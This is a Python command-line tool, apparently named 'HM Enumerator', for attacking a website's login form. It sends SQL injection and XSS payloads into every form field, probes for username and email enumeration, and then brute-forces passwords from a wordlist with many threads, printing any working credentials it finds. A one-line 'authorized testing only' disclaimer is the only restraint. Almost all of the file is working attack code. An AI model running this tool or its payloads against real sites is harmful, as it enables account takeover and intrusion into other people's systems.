#!/usr/bin/env python3
import sys, requests, re
from time import sleep
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, urljoin

# minimal colors
class C:
    R = '\033[91m'; G = '\033[92m'; Y = '\033[93m'; B = '\033[94m'; N = '\033[0m'; U = '\033[4m'; P = '\033[95m'

BANNER = f"""{C.R}
██╗░░██╗███╗░░░███╗███████╗███╗░░██╗
██║░░██║████╗░████║██╔════╝████╗░██║
███████║██╔████╔██║█████╗░░██╔██╗██║
██╔══██║██║╚██╔╝██║██╔══╝░░██║╚████║
██║░░██║██║░╚═╝░██║███████╗██║░╚███║
╚═╝░░╚═╝╚═╝░░░░░╚═╝  ╚══════╝╚═╝░░╚══╝
{C.N}"""

class HM:
    def __init__(self, target, threads=10, username_field=None, password_field=None, suppress_csrf_warning=True):
        self.s = requests.Session()
        self.headers = {'User-Agent':'Mozilla/5.0','Content-Type':'application/x-www-form-urlencoded'}
        self.target = target.rstrip('/')
        self.base = self._base(target)
        self.threads = threads
        self.u_field = username_field
        self.p_field = password_field
        self.suppress_csrf = suppress_csrf_warning
        self.csrf_name = None
        self.csrf_value = None
        self.vulns = {'SQLi':False,'XSS':False,'Username_Enumeration':False,'Email_Enumeration':False}

    def _base(self, u):
        p = urlparse(u); return f"{p.scheme}://{p.netloc}"

    def _say(self,s,kind='info'):
        sym = {'info':f"{C.B}[*]{C.N}",'ok':f"{C.G}[+]{C.N}",'warn':f"{C.Y}[!]{C.N}",'err':f"{C.R}[-]{C.N}",'imp':f"{C.P}[!]{C.N}{C.U}"}
        print(f"{sym.get(kind,'[*]')} {s}")

    def fetch_form(self):
        r = self.s.get(self.target, headers=self.headers, timeout=7)
        soup = BeautifulSoup(r.text, 'html.parser')
        form = soup.find('form')
        return form, soup

    def grab_csrf(self, soup=None):
        try:
            if soup is None:
                _, soup = self.fetch_form()
            # common token names
            names = ['csrf_token','_token','authenticity_token','csrfmiddlewaretoken','token']
            for n in names:
                i = soup.find('input', {'name': n})
                if i:
                    self.csrf_name = n
                    self.csrf_value = i.get('value','')
                    return True
            # any hidden input with suspicious name
            for i in soup.find_all('input', {'type':'hidden'}):
                name = i.get('name','')
                if 'csrf' in name or 'token' in name or 'auth' in name:
                    self.csrf_name = name
                    self.csrf_value = i.get('value','')
                    return True
        except Exception:
            pass
        return False

    def _form_action(self, form):
        if not form: return self.target
        action = form.get('action') or self.target
        return action if action.startswith('http') else urljoin(self.base, action)

    def test_sqli(self):
        payloads = ["'", "\"", "' OR '1'='1", "\" OR \"1\"=\"1", "' OR 1=1--", "1' UNION SELECT null,table_name FROM information_schema.tables--"]
        try:
            form, soup = self.fetch_form()
            if not form:
                self._say("No form found for SQLi testing", 'warn'); return
            self.grab_csrf(soup)
            action = self._form_action(form)
            inputs = [i for i in form.find_all('input') if i.get('name')]
            data_template = {i.get('name'):"test" for i in inputs if i.get('name') and i.get('type')!='submit'}
            if not data_template:
                self._say("No suitable inputs for SQLi test", 'warn'); return
            errors = ["SQL syntax","MySQL server","ORA-00933","unclosed quotation mark","SQL command not properly ended","syntax error"]
            for p in payloads:
                d = data_template.copy()
                for k in d: d[k]=p
                if self.csrf_name and self.csrf_value: d[self.csrf_name]=self.csrf_value
                r = self.s.post(action, headers=self.headers, data=d, timeout=7)
                if any(e.lower() in r.text.lower() for e in errors):
                    self.vulns['SQLi']=True; self._say(f"Potential SQLi with payload: {p}", 'ok'); return
        except Exception as e:
            self._say(f"SQLi test error: {e}", 'err')

    def test_xss(self):
        payloads = ["<script>alert(1)</script>","\"><script>alert(1)</script>","'><script>alert(1)</script>","<img src=x onerror=alert(1)>","<svg/onload=alert(1)>"]
        try:
            form, soup = self.fetch_form()
            if not form:
                self._say("No form found for XSS testing", 'warn'); return
            self.grab_csrf(soup)
            action = self._form_action(form)
            inputs = [i for i in form.find_all('input') if i.get('name')]
            data_template = {i.get('name'):"test" for i in inputs if i.get('name') and i.get('type')!='submit'}
            if not data_template:
                self._say("No suitable inputs for XSS test", 'warn'); return
            for p in payloads:
                d = data_template.copy()
                for k in d: d[k]=p
                if self.csrf_name and self.csrf_value: d[self.csrf_name]=self.csrf_value
                r = self.s.post(action, headers=self.headers, data=d, timeout=7)
                if p in r.text:
                    self.vulns['XSS']=True; self._say(f"Potential XSS with payload: {p}", 'ok'); return
        except Exception as e:
            self._say(f"XSS test error: {e}", 'err')

    def test_enumeration(self):
        users = ["admin","administrator","test","user","demo"]
        emails = ["admin@example.com","test@example.com","user@example.com","nonexistent@example123456.com"]
        try:
            form, soup = self.fetch_form()
            if not form:
                self._say("No form found for enumeration", 'warn'); return
            self.grab_csrf(soup)
            action = self._form_action(form)
            inputs = form.find_all('input')
            # detect fields
            uname = self.u_field
            pfield = self.p_field
            email_field = None
            if not uname or not pfield:
                for i in inputs:
                    n = (i.get('name') or "").lower()
                    if not uname and any(x in n for x in ('user','name','login','username')) and 'email' not in n:
                        uname = i.get('name')
                    if not email_field and any(x in n for x in ('email','mail')):
                        email_field = i.get('name')
                    if not pfield and 'pass' in n:
                        pfield = i.get('name')
            # username enumeration
            if uname:
                val, inv = [], []
                for u in users:
                    d = {uname:u}
                    if pfield: d[pfield]="wrong"
                    if self.csrf_name and self.csrf_value: d[self.csrf_name]=self.csrf_value
                    r = self.s.post(action, headers=self.headers, data=d, timeout=7)
                    if u=="demo": inv.append(r.text)
                    else: val.append(r.text)
                if val and inv and val[0]!=inv[0]:
                    self.vulns['Username_Enumeration']=True; self._say("Potential username enumeration", 'ok')
            # email enumeration
            if email_field:
                val, inv = [], []
                for e in emails:
                    d = {email_field:e}
                    if pfield: d[pfield]="wrong"
                    if self.csrf_name and self.csrf_value: d[self.csrf_name]=self.csrf_value
                    r = self.s.post(action, headers=self.headers, data=d, timeout=7)
                    if "nonexistent" in e: inv.append(r.text)
                    else: val.append(r.text)
                if val and inv and val[0]!=inv[0]:
                    self.vulns['Email_Enumeration']=True; self._say("Potential email enumeration", 'ok')
        except Exception as e:
            self._say(f"Enumeration test error: {e}", 'err')

    def print_report(self):
        self._say("Vulnerability Scan Results:", 'info')
        print(f"\n{'VULN':<25}{'STATUS':<10}")
        print("-"*35)
        for k,v in self.vulns.items():
            print(f"{k:<25}{(C.R+'Vulnerable'+C.N) if v else (C.G+'Not Vulnerable'+C.N)}")
        print()

    def check_email(self, email, test_password="password123"):
        # attempt login using target url directly (like original)
        self.grab_csrf()
        ufield = self.u_field or 'useremail'
        pfield = self.p_field or 'userpassword'
        d = {ufield:email, pfield:test_password}
        if self.csrf_name and self.csrf_value: d[self.csrf_name]=self.csrf_value
        try:
            r = self.s.post(self.target, headers=self.headers, data=d, allow_redirects=False, timeout=7)
            if "We cant found any acount for this email" in r.text:
                return {'status':'invalid','message':'Email does not exist'}
            if r.status_code==302:
                return {'status':'valid','message':'Email exists (valid credentials)'}
            if "Wrong credentials" in r.text or "invalid" in r.text.lower():
                return {'status':'valid','message':'Email exists (invalid password)'}
            return {'status':'unknown','message':'Unknown response'}
        except Exception as e:
            return {'status':'error','message':str(e)}

    def check_password(self, email, password):
        self.grab_csrf()
        ufield = self.u_field or 'useremail'
        pfield = self.p_field or 'userpassword'
        d = {ufield:email, pfield:password}
        if self.csrf_name and self.csrf_value: d[self.csrf_name]=self.csrf_value
        try:
            r = self.s.post(self.target, headers=self.headers, data=d, allow_redirects=False, timeout=10)
            if r.status_code==302:
                return {'status':'valid','email':email,'password':password}
            if "Wrong credentials" in r.text or "invalid" in r.text.lower():
                return {'status':'invalid'}
            return {'status':'unknown'}
        except Exception as e:
            return {'status':'error','message':str(e)}

    def enumerate_credentials(self, email_file, password_file):
        self._say("Starting vulnerability scan...", 'info')
        self.test_sqli(); self.test_xss(); self.test_enumeration(); self.print_report()

        try:
            emails = [l.strip() for l in open(email_file) if l.strip()]
        except FileNotFoundError:
            self._say(f"Email file '{email_file}' not found", 'err'); return
        self._say("Checking for CSRF token...", 'info')
        if self.grab_csrf():
            self._say(f"Found CSRF token: {self.csrf_name}", 'ok')
        else:
            if not self.suppress_csrf: self._say("CSRF token not found, proceeding without it", 'warn')

        valid = []
        for e in emails:
            r = self.check_email(e)
            if r['status']=='valid':
                self._say(f"Valid email: {e} - {r['message']}", 'ok'); valid.append(e)
            else:
                self._say(f"Invalid email: {e} - {r['message']}", 'err')
        if not valid:
            self._say("No valid emails found. Exiting.", 'warn'); return

        print("\n".join([f"  - {x}" for x in valid]))
        if input("\nProceed with password brute-forcing? (Y/n): ").strip().lower() not in ('','y','yes'):
            self._say("Operation cancelled", 'warn'); return

        try:
            passwords = [l.strip() for l in open(password_file) if l.strip()]
        except FileNotFoundError:
            self._say(f"Password file '{password_file}' not found", 'err'); return

        creds = []
        for email in valid:
            self._say(f"Testing passwords for: {email}", 'info')
            with ThreadPoolExecutor(max_workers=self.threads) as ex:
                futures = {ex.submit(self.check_password, email, pwd): pwd for pwd in passwords}
                for fut in as_completed(futures):
                    pwd = futures[fut]
                    res = fut.result()
                    if isinstance(res, dict) and res.get('status')=='valid':
                        self._say(f"CREDENTIALS FOUND: {res['email']}:{res['password']}", 'imp')
                        creds.append((res['email'],res['password']))
                        # cancel others
                        for f in futures:
                            f.cancel()
                        break
                    elif isinstance(res, dict) and res.get('status')=='invalid':
                        print(f"{C.R}[-]{C.N} Testing: {email}:{pwd.ljust(20)}", end='\r')
        # final
        if creds:
            self._say("Successful logins:", 'ok')
            for e,p in creds: print(f"  - {e}:{p}")
        else:
            self._say("No valid credentials found", 'err')

def main():
    print(BANNER)
    print(f"{C.B}[*]{C.P} HM Enumerator (min){C.N}  For authorized testing only\n")
    if len(sys.argv)!=3:
        print(f"Usage: python3 {sys.argv[0]} <emails.txt> <passwords.txt>"); sys.exit(1)
    target = input("Enter target URL (e.g., http://example.com/login.php): ").strip()
    if not target: print("Target URL cannot be empty"); sys.exit(1)
    try:
        threads = int(input("Enter number of threads (default 10): ").strip() or 10)
    except:
        threads = 10
    print("\nYou can provide form field names (press Enter to auto-detect).")
    uf = input("Username/email field name (e.g., useremail): ").strip() or None
    pf = input("Password field name (e.g., userpassword): ").strip() or None

    tool = HM(target, threads=threads, username_field=uf, password_field=pf, suppress_csrf_warning=True)
    tool.enumerate_credentials(sys.argv[1], sys.argv[2])

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nExiting..."); sys.exit(0)

